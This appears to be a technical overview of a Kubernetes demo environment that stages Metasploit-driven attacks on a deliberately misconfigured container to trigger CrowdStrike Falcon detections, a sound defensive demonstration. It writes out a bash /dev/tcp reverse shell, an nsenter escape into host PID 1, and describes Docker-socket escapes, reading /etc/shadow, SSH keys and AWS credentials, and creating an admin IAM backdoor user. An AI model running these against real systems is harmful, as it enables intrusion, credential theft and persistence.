# Technical Overview: How the Demo Scenarios Work

## Architecture

This demo platform uses a **Kubernetes-based attack simulation environment** to demonstrate CrowdStrike Falcon's detection capabilities. Each scenario orchestrates a controlled attack chain that triggers realistic security events monitored by Falcon sensors.

### Core Components

```
┌─────────────────────────────────────────────────────────────┐
│                     Kubernetes Cluster                       │
│  ┌────────────────┐              ┌────────────────────┐    │
│  │  Attack Server │◄─────────────│  Victim Container  │    │
│  │  (Metasploit)  │   Reverse    │   (Target)         │    │
│  │                │    Shell     │                    │    │
│  └────────────────┘              └────────────────────┘    │
│         │                                   │               │
│         └───────────────┬───────────────────┘               │
│                         │                                   │
│                  ┌──────▼──────┐                           │
│                  │  Host Node   │                           │
│                  │ (Falcon Agent)│                          │
│                  └──────────────┘                           │
└─────────────────────────────────────────────────────────────┘
                           │
                           ▼
                  CrowdStrike Cloud
                   (Detections)
```

## Execution Flow

### 1. Infrastructure Deployment

The orchestrator (`demo-orchestrator.sh`) deploys two types of Kubernetes resources:

**ConfigMap**: Contains attack scripts stored as YAML data blocks
- Post-exploitation commands (credential theft, enumeration)
- Metasploit resource scripts (startup.rc, post_exploit.template)
- Mounted into containers at `/scripts`

**Deployments**: Two pods per scenario
- **Attack Server**: Ubuntu container running Metasploit Framework
  - Installs MSF via official installer on startup
  - Opens reverse shell listener on port 4444
  - Executes post-exploitation commands automatically
  - Falcon injection disabled (annotation prevents sensor)

- **Victim Container**: Target with specific misconfigurations
  - Scenario 1: Standard container with network access
  - Scenario 2: Privileged container with `hostPID`, `hostNetwork`, and Docker socket mounted
  - Initiates reverse shell connection to attack server
  - **Has Falcon sensor** (injection enabled) to detect malicious activity

### 2. Attack Execution Mechanism

The attack follows a **Metasploit-driven automation pattern**:

```bash
# Phase 1: Server starts Metasploit listener
msfconsole -q -r startup.rc -r - <<EOF &
sleep 120  # Keep alive for 2 minutes
exit -y
EOF

# Phase 2: Victim connects back
/app/demo-scripts/connect-demo.sh
# Executes: /bin/bash -i >& /dev/tcp/demo-server/4444 0>&1
```

Once connected, Metasploit **automatically executes** the post-exploitation script containing the attack chain commands. This creates a realistic attack flow where actions happen programmatically, not via manual typing.

### 3. Detection Points

**Falcon sensors on the host nodes** monitor container activity through:

**System Call Monitoring**: Detects suspicious processes
- `nsenter` for container escape
- `curl` downloading enumeration tools (LinPEAS)
- AWS CLI credential enumeration

**File Access Monitoring**: Triggers on sensitive file reads
- `/etc/shadow`, `/etc/passwd`
- SSH private keys in `/root/.ssh/`
- Cloud credential files (`~/.aws/credentials`)

**Network Monitoring**: Identifies malicious connections
- Reverse shell TCP redirects (`/dev/tcp/`)
- Outbound connections to GitHub (tool downloads)
- AWS metadata API queries (169.254.169.254)

**Behavioral Analysis**: Correlates activity patterns
- Rapid IAM user creation + policy attachment
- Multiple access key generation
- Container escape via Docker socket abuse

## Scenario-Specific Techniques

### Scenario 1: Credential Theft Chain

**Key Technical Elements**:
- Uses bash TCP redirect for reverse shell (no netcat binary needed)
- Enumerates AWS credentials from IMDS (Instance Metadata Service)
- Creates IAM backdoor user with `AdministratorAccess` policy
- Downloads tools via `wget` from public GitHub repos
- Escapes container using `nsenter --target 1 --mount --uts --ipc --net --pid`

**Why It Works**: Standard container has access to host PID namespace via `/proc`, allowing `nsenter` to jump into PID 1's namespaces.

### Scenario 2: Container Escape & Lateral Movement

**Key Technical Elements**:
- **Docker Socket Escape**: Container has `/var/run/docker.sock` mounted
  - Uses Docker API to spawn privileged container
  - Mounts host root filesystem at `/host` in new container

- **Host PID Namespace**: Pod runs with `hostPID: true`
  - Can see all host processes via `ps aux`
  - Uses `nsenter --target 1` to break into init namespace

- **Direct Filesystem Access**: Host volume mounted at `/host`
  - Read/write access to entire host filesystem
  - Can modify systemd services, cron jobs, SSH keys

**Why It Works**: Kubernetes security misconfigurations (privileged mode, host namespaces, socket mounting) provide multiple escape vectors that bypass container isolation.

## Orchestration Logic

The `demo-orchestrator.sh` script follows this pattern:

```
1. Deploy ConfigMap with attack scripts
2. Deploy Deployments (server + victim)
3. Wait for pods to be Ready
4. Poll until Metasploit installation completes (~3-5 min)
5. Copy post_exploit.template to MSF workspace
6. Start MSF listener in background (timeout 120s)
7. Sleep 30s for listener establishment
8. Trigger victim to connect
9. Monitor progress (90s attack duration)
10. Display Falcon detection guidance
```

The scripts use **background processes** (`&`) to run non-blocking, allowing the orchestrator to continue while attacks execute asynchronously.

## Detection Timing

**Falcon Detection Pipeline**:
1. **Sensor Observation** (real-time): Host agent sees system call
2. **Event Streaming** (<10s): Telemetry sent to Falcon cloud
3. **Behavioral Analysis** (10-60s): ML models correlate events
4. **Detection Generation** (2-5 min): Alert appears in console

Expected detections appear **3-5 minutes** after attack execution begins, as behavioral patterns require multiple events to correlate.

## Safety Mechanisms

**Isolation**: Attack server has Falcon sensor disabled via annotation, preventing self-detection of Metasploit installation.

**Cleanup**: All resources tagged with `app.kubernetes.io/part-of=crowdstrike-demo` label, enabling one-command cleanup: `kubectl delete all,configmap -l app.kubernetes.io/part-of=crowdstrike-demo`

**Timeout**: Metasploit automatically exits after 120 seconds, preventing indefinite resource consumption.

## Key Design Decisions

**Why Metasploit?**: Industry-standard attack framework that Falcon specifically detects, providing realistic signatures.

**Why ConfigMaps for Scripts?**: Allows easy customization without rebuilding container images; scripts can be edited and reapplied dynamically.

**Why Ubuntu Base Image?**: Provides full GNU toolchain (`bash`, `curl`, `nsenter`) needed for realistic attack chains; mirrors common production containers.

**Why Background Execution?**: Enables orchestrator to continue monitoring and timing while attack runs, improving demo flow and user experience.
